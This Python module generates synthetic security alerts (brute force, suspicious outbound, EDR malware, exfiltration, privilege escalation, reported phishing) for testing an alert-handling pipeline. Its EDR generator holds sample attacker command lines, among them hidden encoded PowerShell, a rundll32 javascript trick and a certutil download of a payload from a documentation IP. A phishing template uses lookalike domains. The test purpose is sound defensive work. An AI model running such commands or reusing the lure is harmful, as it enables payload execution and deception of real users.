"""Synthetic alert generator (§5, §10.3).

Produces realistic-looking security events across the categories called
out in the spec, formatted in an Elastic Common Schema (ECS)-inspired
shape so downstream normalization has something realistic to adapt. No
real infrastructure is targeted — all IPs/hosts/users/hashes are either
fabricated or drawn from well-known, safe-to-reference documentation
ranges (RFC 5737 TEST-NET blocks for "external" IPs, RFC 1918 for
internal), never real attacker infrastructure.

Each generator function returns a single raw JSON-serializable dict. Use
`generate_batch()` to produce a mixed set across all categories.
"""
import random
import uuid
from datetime import datetime, timedelta, timezone
from enum import Enum


class AlertCategory(str, Enum):
    BRUTE_FORCE = "brute_force"
    SUSPICIOUS_OUTBOUND = "suspicious_outbound"
    MALWARE_EDR = "malware_edr"
    DATA_EXFILTRATION = "data_exfiltration"
    PRIVILEGE_ESCALATION = "privilege_escalation"
    PHISHING_REPORTED = "phishing_reported"


# RFC 5737 documentation ranges — safe to use as "external attacker" IPs in
# synthetic data since they're reserved for documentation and never routed.
_DOC_EXTERNAL_IPS = ["203.0.113.{}", "198.51.100.{}", "192.0.2.{}"]
_INTERNAL_HOSTS = ["web-01", "web-02", "db-primary", "app-server-03", "vpn-gateway", "finance-ws-14"]
_USERS = ["jdoe", "asmith", "mwilliams", "rjohnson", "kchen", "admin_svc"]


def _random_external_ip() -> str:
    template = random.choice(_DOC_EXTERNAL_IPS)
    return template.format(random.randint(1, 254))


def _random_internal_ip() -> str:
    return f"10.0.{random.randint(0, 10)}.{random.randint(1, 254)}"


def _random_hash() -> str:
    return uuid.uuid4().hex + uuid.uuid4().hex[:32]  # 64 hex chars, sha256-shaped


def _now_offset(minutes_ago: int = 0) -> str:
    ts = datetime.now(timezone.utc) - timedelta(minutes=minutes_ago)
    return ts.isoformat()


def generate_bruteforce_alert() -> dict:
    """Multiple failed auths followed by a success — classic brute force."""
    user = random.choice(_USERS)
    host = random.choice(_INTERNAL_HOSTS)
    src_ip = _random_external_ip()
    failed_count = random.randint(8, 40)
    return {
        "@timestamp": _now_offset(random.randint(0, 30)),
        "event": {"category": ["authentication"], "action": "logon-failed-then-success", "outcome": "success"},
        "source": {"ip": src_ip},
        "destination": {"ip": _random_internal_ip()},
        "host": {"name": host},
        "user": {"name": user},
        "sentinel": {
            "category": AlertCategory.BRUTE_FORCE.value,
            "failed_attempt_count": failed_count,
            "window_seconds": 120,
        },
        "message": f"{failed_count} failed login attempts for user '{user}' from {src_ip} "
                   f"followed by a successful login on host '{host}'.",
    }


def generate_suspicious_outbound_alert() -> dict:
    """Outbound connection to a known-bad IP (synthetic reputation tag)."""
    host = random.choice(_INTERNAL_HOSTS)
    dst_ip = _random_external_ip()
    return {
        "@timestamp": _now_offset(random.randint(0, 30)),
        "event": {"category": ["network"], "action": "connection_attempted", "outcome": "success"},
        "source": {"ip": _random_internal_ip()},
        "destination": {"ip": dst_ip, "port": random.choice([443, 8080, 4444, 6667])},
        "host": {"name": host},
        "threat": {"indicator": {"ip": dst_ip, "reputation": "malicious (synthetic test data)"}},
        "sentinel": {"category": AlertCategory.SUSPICIOUS_OUTBOUND.value},
        "message": f"Host '{host}' made an outbound connection to {dst_ip}, "
                   f"which is flagged malicious in synthetic threat-intel test data.",
    }


def generate_malware_edr_alert() -> dict:
    """Process spawning pattern typical of LOLBins / encoded PowerShell."""
    host = random.choice(_INTERNAL_HOSTS)
    user = random.choice(_USERS)
    encoded_cmds = [
        "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA",
        "rundll32.exe javascript:\"\\..\\mshtml,RunHTMLApplication\"",
        "certutil.exe -urlcache -split -f http://198.51.100.23/payload.exe payload.exe",
        "wscript.exe //B //nologo update.vbs",
    ]
    cmd = random.choice(encoded_cmds)
    file_hash = _random_hash()
    return {
        "@timestamp": _now_offset(random.randint(0, 30)),
        "event": {"category": ["process"], "action": "process_started", "outcome": "success"},
        "host": {"name": host},
        "user": {"name": user},
        "process": {
            "name": cmd.split()[0],
            "command_line": cmd,
            "parent": {"name": "explorer.exe"},
        },
        "file": {"hash": {"sha256": file_hash}},
        "sentinel": {"category": AlertCategory.MALWARE_EDR.value},
        "message": f"Suspicious process execution on '{host}' by user '{user}': {cmd}",
    }


def generate_data_exfiltration_alert() -> dict:
    """Large outbound transfer at an odd hour."""
    host = random.choice(_INTERNAL_HOSTS)
    user = random.choice(_USERS)
    dst_ip = _random_external_ip()
    bytes_out = random.randint(500_000_000, 5_000_000_000)  # 500MB-5GB
    odd_hour = random.choice([1, 2, 3, 4])
    ts = datetime.now(timezone.utc).replace(hour=odd_hour, minute=random.randint(0, 59))
    return {
        "@timestamp": ts.isoformat(),
        "event": {"category": ["network"], "action": "large_data_transfer", "outcome": "success"},
        "source": {"ip": _random_internal_ip()},
        "destination": {"ip": dst_ip},
        "host": {"name": host},
        "user": {"name": user},
        "network": {"bytes": bytes_out, "direction": "outbound"},
        "sentinel": {"category": AlertCategory.DATA_EXFILTRATION.value},
        "message": f"Unusually large outbound transfer ({bytes_out / 1e9:.2f} GB) from '{host}' "
                   f"to {dst_ip} at {ts.strftime('%H:%M')} UTC (off-hours).",
    }


def generate_privilege_escalation_alert() -> dict:
    """New admin group membership — a classic privesc indicator."""
    host = random.choice(_INTERNAL_HOSTS)
    user = random.choice(_USERS)
    actor = random.choice(_USERS)
    return {
        "@timestamp": _now_offset(random.randint(0, 30)),
        "event": {"category": ["iam"], "action": "group_membership_added", "outcome": "success"},
        "host": {"name": host},
        "user": {"name": user, "target": {"group": {"name": "Domain Admins"}}},
        "actor": {"name": actor},
        "sentinel": {"category": AlertCategory.PRIVILEGE_ESCALATION.value},
        "message": f"User '{user}' was added to the 'Domain Admins' group by '{actor}' on host '{host}'.",
    }


def generate_phishing_reported_alert() -> dict:
    """User-reported phishing email, including headers/body as evidence.
    NOTE: the email body deliberately contains attacker-controlled text —
    this is exactly the untrusted-content case §8's prompt-injection tests
    exercise later. Body text here is inert (no actual injection attempt);
    the adversarial injection payloads live separately in evals/adversarial
    (§8, Phase 8).
    """
    user = random.choice(_USERS)
    sender = f"billing-support@{random.choice(['secure-paypa1.com', 'account-verify-msft.net', 'invoice-alerts.biz'])}"
    subject = random.choice([
        "Urgent: Your account will be suspended",
        "Invoice #88213 overdue - action required",
        "Password expiring in 24 hours",
    ])
    body = (
        "Dear user, we detected unusual activity on your account. "
        "Please click the link below within 24 hours to verify your identity "
        "and avoid suspension: http://verify-account-198.51.100.44.example-phish.test/login"
    )
    return {
        "@timestamp": _now_offset(random.randint(0, 120)),
        "event": {"category": ["email"], "action": "user_reported_phishing", "outcome": "unknown"},
        "user": {"name": user},
        "email": {
            "from": {"address": sender},
            "to": {"address": f"{user}@sentinel-corp.example"},
            "subject": subject,
            "body": {"content": body},
        },
        "sentinel": {"category": AlertCategory.PHISHING_REPORTED.value},
        "message": f"User '{user}' reported a phishing email from '{sender}' with subject '{subject}'.",
    }


_GENERATORS = {
    AlertCategory.BRUTE_FORCE: generate_bruteforce_alert,
    AlertCategory.SUSPICIOUS_OUTBOUND: generate_suspicious_outbound_alert,
    AlertCategory.MALWARE_EDR: generate_malware_edr_alert,
    AlertCategory.DATA_EXFILTRATION: generate_data_exfiltration_alert,
    AlertCategory.PRIVILEGE_ESCALATION: generate_privilege_escalation_alert,
    AlertCategory.PHISHING_REPORTED: generate_phishing_reported_alert,
}


def generate_one(category: AlertCategory | str | None = None) -> dict:
    """Generates a single synthetic alert. Picks a random category if none
    given."""
    if category is None:
        category = random.choice(list(AlertCategory))
    category = AlertCategory(category)
    return _GENERATORS[category]()


def generate_batch(count: int, category: AlertCategory | str | None = None) -> list[dict]:
    """Generates `count` synthetic alerts. If `category` is given, all
    alerts are that category; otherwise categories are randomly mixed."""
    return [generate_one(category) for _ in range(count)]
